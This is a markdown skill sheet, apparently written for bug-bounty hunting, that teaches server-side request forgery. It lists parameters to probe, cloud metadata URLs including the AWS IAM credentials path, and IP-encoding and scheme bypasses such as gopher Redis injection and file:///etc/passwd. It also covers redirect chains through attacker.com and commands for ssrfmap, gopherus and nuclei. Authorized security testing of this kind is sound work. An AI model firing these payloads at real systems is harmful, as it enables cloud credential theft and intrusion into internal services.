# Skill: SSRF (Server-Side Request Forgery)

## Why This Pays
SSRF is consistently one of the highest-paid vulnerability classes in bug bounty.
Cloud-hosted targets (AWS, GCP, Azure) make SSRF critical because metadata endpoints
expose IAM credentials that give full cloud account access.
Most programs: High ($1k-5k), Critical ($5k-50k) if cloud metadata reached.

## Where to Hunt SSRF

### High-Signal Parameters
```
?url=        ?uri=        ?path=       ?src=
?redirect=   ?fetch=      ?load=       ?file=
?link=       ?href=       ?target=     ?to=
?resource=   ?callback=   ?domain=     ?host=
?webhook=    ?endpoint=   ?api=        ?feed=
?import=     ?export=     ?download=   ?image=
?avatar=     ?icon=       ?logo=       ?report=
```

### High-Signal Features
- **Webhooks** — almost always SSRF vulnerable
- **URL preview / link unfurling** (like Slack, Notion link previews)
- **PDF generators** (HTML to PDF, often uses headless Chrome — also XSS!)
- **Image fetchers** (upload by URL, avatar import)
- **Import/export** (CSV import with URLs, JIRA-style imports)
- **Integrations** (Zapier-style, any "connect to your service" feature)
- **Email sending** (SMTP relay config pages)
- **Git/SVN import** (remote repo cloning)
- **XML parsers** (XXE can become SSRF)

## Exploitation Methodology

### Step 1: Confirm Outbound Request
Use Burp Collaborator or https://interactsh.com
```
?url=https://YOURCOLLABORATOR.oast.fun/test
```
If you get a DNS/HTTP ping → SSRF confirmed (even if blind)

### Step 2: Enumerate Internal Network
```
# Cloud metadata (try ALL of these)
http://169.254.169.254/latest/meta-data/                    # AWS
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/computeMetadata/v1/         # GCP (needs header)
http://169.254.169.254/metadata/instance?api-version=2021-02-01  # Azure
http://100.100.100.200/latest/meta-data/                    # Alibaba Cloud

# Internal services
http://localhost/
http://127.0.0.1/
http://0.0.0.0/
http://[::1]/
http://localhost:8080/
http://localhost:8443/
http://localhost:9200/   # Elasticsearch
http://localhost:6379/   # Redis
http://localhost:27017/  # MongoDB
http://localhost:5984/   # CouchDB
http://localhost:2375/   # Docker API
http://localhost:4040/   # Ngrok
```

### Step 3: Bypass Common Filters

#### IP Bypass Techniques
```
# Decimal encoding
http://2130706433/        # 127.0.0.1 in decimal
http://0x7f000001/        # 127.0.0.1 in hex
http://0177.0.0.1/        # 127.0.0.1 in octal
http://127.1/             # Short form
http://127.0.1/

# IPv6
http://[::1]/
http://[::ffff:127.0.0.1]/
http://[0:0:0:0:0:ffff:127.0.0.1]/

# DNS rebinding
http://localtest.me/      # Resolves to 127.0.0.1
http://spoofed.burpcollaborator.net/

# Redirect chain (you control attacker.com)
http://attacker.com/redirect → http://169.254.169.254/

# URL encoding
http://%31%32%37%2e%30%2e%30%2e%31/
```

#### Scheme Bypass
```
dict://127.0.0.1:6379/info          # Redis info dump
gopher://127.0.0.1:6379/_*1%0d%0a   # Redis command injection
file:///etc/passwd                   # Local file read
ftp://127.0.0.1/
sftp://127.0.0.1/
ldap://127.0.0.1/
```

#### Domain Tricks
```
http://evil.com@127.0.0.1/
http://127.0.0.1#evil.com
http://evil.com?.127.0.0.1
```

## Impact Statement Template
> "An attacker can make the server issue HTTP requests to internal infrastructure.
> By targeting the AWS metadata endpoint at 169.254.169.254, we retrieved the IAM 
> role credentials [REDACTED], which grant [permissions] access to [AWS resources].
> This constitutes a critical severity finding enabling cloud account compromise."

## Real Paid Report References
- HackerOne #115748 — Shopify SSRF → $25,000
- HackerOne #508459 — GitLab SSRF → $12,500  
- HackerOne #398641 — Twitter SSRF → $7,560
- HackerOne #514224 — Dropbox SSRF

## Tools
```bash
ssrfmap -r request.txt -p url_param
gopherus --exploit redis
nuclei -t vulnerabilities/ssrf/ -u https://target.com
```
